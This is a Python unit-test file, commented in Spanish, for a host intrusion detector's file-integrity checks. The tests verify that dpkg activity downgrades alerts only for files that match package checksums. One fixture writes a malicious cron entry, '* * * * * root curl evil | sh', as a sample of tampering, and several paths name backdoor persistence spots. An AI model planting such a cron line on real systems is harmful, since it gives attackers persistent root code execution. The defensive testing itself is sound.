"""La actividad de paquetes (un `touch` a /var/log/dpkg.log basta para fingirla) solo rebaja lo que COINCIDE con el paquete instalado.

Todo con rutas temporales y pkgcheck simulado: no depende de los paquetes reales del equipo."""
import hashlib
import os
import tempfile
import time
import unittest
from unittest import mock

from helpers import Env, core
from sentinel import fim, pkgcheck


def entrada(sha="a" * 64, size=10, mtime=1):
    return {"mode": 0o644, "uid": 0, "gid": 0, "size": size, "mtime": mtime, "ino": 5, "type": "f", "sha": sha}


class ActividadDePaquetesTests(unittest.TestCase):
    def setUp(self):
        self.e = Env()
        self.addCleanup(self.e.close)
        self.v = fim.Fim(self.e.cfg, self.e.alerter, self.e.allow)

    def revisar(self, antes, despues, actividad=True, pristine=False, de_paquete=False):
        """Una revisión con la referencia `antes`, el estado `despues` y la actividad de paquetes y los resultados de pkgcheck simulados."""
        core.atomic_write_json(self.v.path, {"created": core.iso(), "epoch": core.now(), "files": antes, "codigo_en": self.v._codigo_en()})
        with mock.patch.object(fim, "snapshot", return_value=despues), mock.patch.object(self.v, "roots", return_value=[os.path.dirname(p) for p in despues] or ["/etc"]), \
                mock.patch.object(fim, "package_activity", return_value=actividad), mock.patch.object(pkgcheck, "is_pristine", return_value=pristine), \
                mock.patch.object(pkgcheck, "coincide_con_paquete", return_value=de_paquete), mock.patch.object(pkgcheck, "paquete_instalado", return_value=False):
            return self.v.scan()

    def test_touch_de_dpkg_log_detecta_actividad_pero_no_rebaja_por_si_solo(self):
        log = os.path.join(self.e.dir, "dpkg.log")
        self.assertFalse(fim.package_activity(log=log))
        open(log, "w").close()                                             # el touch
        self.assertTrue(fim.package_activity(log=log))
        os.utime(log, (time.time() - 3600, time.time() - 3600))
        self.assertFalse(fim.package_activity(log=log))

    def test_archivo_nuevo_en_cron_d_que_no_es_de_ningun_paquete_da_alto_con_actividad(self):
        res = self.revisar({}, {"/etc/cron.d/puerta": entrada()}, actividad=True, pristine=False)
        self.assertEqual([(r["path"], r["sev"]) for r in res], [("/etc/cron.d/puerta", "high")])
        self.assertEqual([e["sev"] for e in self.e.events("high") if e["kind"] == "added"], ["high"])

    def test_lo_nuevo_en_systemd_y_usr_local_bin_y_sshd_config_tampoco_baja(self):
        for ruta, kind in (("/etc/systemd/system/x.service", "added"), ("/usr/local/bin/x", "added"), ("/etc/ssh/sshd_config", "modified")):
            antes = {ruta: entrada()} if kind == "modified" else {}
            despues = {ruta: entrada("b" * 64, 20, 2)} if kind == "modified" else {ruta: entrada()}
            res = self.revisar(antes, despues, actividad=True)
            self.assertEqual([(r["path"], r["sev"]) for r in res], [(ruta, "high")], ruta)

    def test_un_archivo_que_coincide_con_el_paquete_si_se_rebaja(self):
        res = self.revisar({}, {"/usr/bin/herramienta": entrada()}, actividad=True, pristine=True)
        self.assertEqual(res, [])                                          # es el del paquete: se acepta en la referencia sin alertar
        self.assertTrue(any(e["kind"] == "rutina" for e in self.e.events()))

    def test_sin_actividad_de_paquetes_un_archivo_de_sentinel_no_se_rebaja(self):
        antes = {"/opt/sentinel/sentinel/core.py": entrada()}
        despues = {"/opt/sentinel/sentinel/core.py": entrada("b" * 64, 20, 2)}
        res = self.revisar(antes, despues, actividad=False, de_paquete=True)
        self.assertEqual([r["sev"] for r in res], ["high"])

    def test_archivo_de_sentinel_con_actividad_solo_baja_si_coincide_con_sentinel_md5sums(self):
        ruta = "/opt/sentinel/sentinel/core.py"
        antes, despues = {ruta: entrada()}, {ruta: entrada("b" * 64, 20, 2)}
        self.assertEqual([r["sev"] for r in self.revisar(antes, despues, actividad=True, de_paquete=False)], ["high"])      # alguien lo cambió y tocó dpkg.log
        self.assertEqual([r["sev"] for r in self.revisar(antes, despues, actividad=True, de_paquete=True)], ["info"])       # es la actualización de verdad

    def test_la_configuracion_de_sentinel_nunca_se_rebaja_durante_una_actualizacion(self):
        ruta = "/etc/sentinel/sentinel.conf"
        antes, despues = {ruta: entrada()}, {ruta: entrada("b" * 64, 20, 2)}
        res = self.revisar(antes, despues, actividad=True, pristine=False, de_paquete=True)       # aunque pkgcheck dijera que coincide con el paquete
        self.assertEqual([(r["path"], r["sev"]) for r in res], [(ruta, "high")])
        with mock.patch.object(pkgcheck, "coincide_con_paquete", return_value=True):
            self.assertFalse(fim.coincide_con_sentinel(ruta))
            self.assertFalse(fim.coincide_con_sentinel("/private/etc/sentinel/sentinel.conf"))
            self.assertTrue(fim.coincide_con_sentinel("/opt/sentinel/sentinel/core.py"))
            self.assertFalse(fim.coincide_con_sentinel("/etc/ssh/sshd_config"))

    def test_si_la_gravedad_del_mismo_aviso_sube_se_avisa_de_nuevo(self):
        ruta = "/opt/sentinel/sentinel/core.py"
        antes, despues = {ruta: entrada()}, {ruta: entrada("b" * 64, 20, 2)}
        self.revisar(antes, despues, actividad=True, de_paquete=True)         # primero rebajado a «info»
        self.revisar(antes, despues, actividad=False)                         # luego, sin actividad, el mismo cambio es «high»
        sevs = [e["sev"] for e in self.e.events() if e["kind"] == "modified"]
        self.assertEqual(sorted(sevs), ["high", "info"])
        self.revisar(antes, despues, actividad=False)                         # y repetido con la misma gravedad no se vuelve a avisar
        self.assertEqual(len([e for e in self.e.events() if e["kind"] == "modified"]), 2)


class CoincideConPaqueteTests(unittest.TestCase):
    def test_solo_cuenta_la_lista_del_paquete_pedido_y_el_contenido_exacto(self):
        d = tempfile.mkdtemp()
        self.addCleanup(__import__("shutil").rmtree, d, True)
        archivo = os.path.join(d, "core.py")
        with open(archivo, "wb") as f:
            f.write(b"print(1)\n")
        md5 = hashlib.md5(b"print(1)\n").hexdigest()
        info = os.path.join(d, "info"); os.makedirs(info)
        with open(os.path.join(info, "sentinel.md5sums"), "w") as f:
            f.write(f"{md5}  {archivo.lstrip('/')}\n")
        with open(os.path.join(info, "otro.md5sums"), "w") as f:
            f.write(f"{md5}  {archivo.lstrip('/')}\n")
        self.assertTrue(pkgcheck.coincide_con_paquete(archivo, "sentinel", info))
        self.assertFalse(pkgcheck.coincide_con_paquete(archivo, "inexistente", info))          # sin dpkg o sin esa lista: no se rebaja
        with open(archivo, "wb") as f:
            f.write(b"print(2)\n")
        self.assertFalse(pkgcheck.coincide_con_paquete(archivo, "sentinel", info))


COINCIDE_ORIGINAL = fim.coincide_con_conffile


class ConffilesTests(unittest.TestCase):
    """Los archivos de configuración de los paquetes (md5 en dpkg `status`, no en los .md5sums) con un `status` simulado."""

    def setUp(self):
        self.e = Env()
        self.addCleanup(self.e.close)
        self.v = fim.Fim(self.e.cfg, self.e.alerter, self.e.allow)
        self.d = self.e.dir
        self.info = os.path.join(self.d, "dpkgx", "info"); os.makedirs(self.info)
        self.status = os.path.join(self.d, "dpkgx", "status")
        self.real = os.path.join(self.d, "raiz")
        os.makedirs(os.path.join(self.real, "etc", "cron.d")); os.makedirs(os.path.join(self.real, "etc", "sentinel"))
        pkgcheck._conf_cache.update(stamp=None, idx=None, dir=None)
        self.addCleanup(pkgcheck._conf_cache.update, stamp=None, idx=None, dir=None)

    def escribir(self, ruta, contenido):
        with open(self.real + ruta, "wb") as f:
            f.write(contenido)

    def md5(self, b):
        return hashlib.md5(b).hexdigest()

    def poner_status(self, lineas):
        with open(self.status, "w") as f:
            f.write("Package: paq\nStatus: install ok installed\nConffiles:\n" + "".join(" " + l + "\n" for l in lineas) + "Description: x\n\nPackage: otro\nStatus: install ok installed\n")
        pkgcheck._conf_cache.update(stamp=None, idx=None, dir=None)

    def coincide(self, ruta):
        """pkgcheck leyendo `status` simulado y el contenido desde la carpeta temporal."""
        orig = pkgcheck._md5_de
        with mock.patch.object(pkgcheck, "_md5_de", side_effect=lambda p: orig(self.real + p)), \
                mock.patch.object(pkgcheck, "INFO_DIR", self.info), mock.patch.object(pkgcheck.coincide_con_conffile, "__defaults__", (self.info,)):
            return COINCIDE_ORIGINAL(ruta)

    def revisar(self, ruta, kind, actividad=True):
        antes = {ruta: entrada()} if kind == "modified" else {}
        despues = {ruta: entrada("b" * 64, 20, 2)}
        core.atomic_write_json(self.v.path, {"created": core.iso(), "epoch": core.now(), "files": antes, "codigo_en": self.v._codigo_en()})
        with mock.patch.object(fim, "snapshot", return_value=despues), mock.patch.object(self.v, "roots", return_value=[os.path.dirname(ruta)]), \
                mock.patch.object(fim, "package_activity", return_value=actividad), mock.patch.object(pkgcheck, "is_pristine", return_value=False), \
                mock.patch.object(fim, "coincide_con_conffile", side_effect=self.coincide):
            return self.v.scan()

    def test_conffile_identico_durante_actividad_de_paquetes_sale_info(self):
        self.escribir("/etc/cron.d/paq", b"* * * * * root true\n")
        self.poner_status([f"/etc/cron.d/paq {self.md5(b'* * * * * root true' + chr(10).encode())}"])
        res = self.revisar("/etc/cron.d/paq", "modified")
        self.assertEqual([(r["path"], r["sev"]) for r in res], [("/etc/cron.d/paq", "info")])

    def test_conffile_modificado_conserva_su_gravedad(self):
        self.escribir("/etc/cron.d/paq", b"* * * * * root curl evil | sh\n")
        self.poner_status([f"/etc/cron.d/paq {self.md5(b'* * * * * root true' + chr(10).encode())}"])
        res = self.revisar("/etc/cron.d/paq", "modified")
        self.assertEqual([(r["path"], r["sev"]) for r in res], [("/etc/cron.d/paq", "high")])

    def test_conffile_obsoleto_o_remove_on_upgrade_no_cuenta(self):
        self.escribir("/etc/cron.d/paq", b"hola\n")
        for marca in ("obsolete", "remove-on-upgrade"):
            self.poner_status([f"/etc/cron.d/paq {self.md5(b'hola' + chr(10).encode())} {marca}"])
            self.assertFalse(self.coincide("/etc/cron.d/paq"), marca)
            res = self.revisar("/etc/cron.d/paq", "modified")
            self.assertEqual([r["sev"] for r in res], ["high"], marca)
        self.poner_status(["/etc/cron.d/paq newconffile"])
        self.assertFalse(self.coincide("/etc/cron.d/paq"))

    def test_sin_actividad_de_paquetes_no_se_rebaja_nada(self):
        self.escribir("/etc/cron.d/paq", b"hola\n")
        self.poner_status([f"/etc/cron.d/paq {self.md5(b'hola' + chr(10).encode())}"])
        res = self.revisar("/etc/cron.d/paq", "modified", actividad=False)
        self.assertEqual([(r["path"], r["sev"]) for r in res], [("/etc/cron.d/paq", "high")])

    def test_etc_sentinel_nunca_aunque_status_lo_liste(self):
        self.escribir("/etc/sentinel/sentinel.conf", b"x\n")
        self.poner_status([f"/etc/sentinel/sentinel.conf {self.md5(b'x' + chr(10).encode())}"])
        self.assertFalse(self.coincide("/etc/sentinel/sentinel.conf"))
        res = self.revisar("/etc/sentinel/sentinel.conf", "modified")
        self.assertEqual([r["sev"] for r in res], ["high"])

    def test_la_cache_se_rehace_cuando_apt_cambia_status(self):
        self.escribir("/etc/cron.d/paq", b"hola\n")
        md5 = self.md5(b"hola" + chr(10).encode())
        self.poner_status(["/etc/cron.d/otro " + md5])
        self.assertEqual(pkgcheck.conffiles(self.info), {"/etc/cron.d/otro": md5})
        self.assertIs(pkgcheck.conffiles(self.info), pkgcheck.conffiles(self.info))             # misma marca: no se vuelve a leer
        self.poner_status(["/etc/cron.d/paq " + md5])
        os.utime(self.status, ns=(1, os.stat(self.status).st_mtime_ns + 10**9))
        self.assertEqual(pkgcheck.conffiles(self.info), {"/etc/cron.d/paq": md5})


if __name__ == "__main__":
    unittest.main()
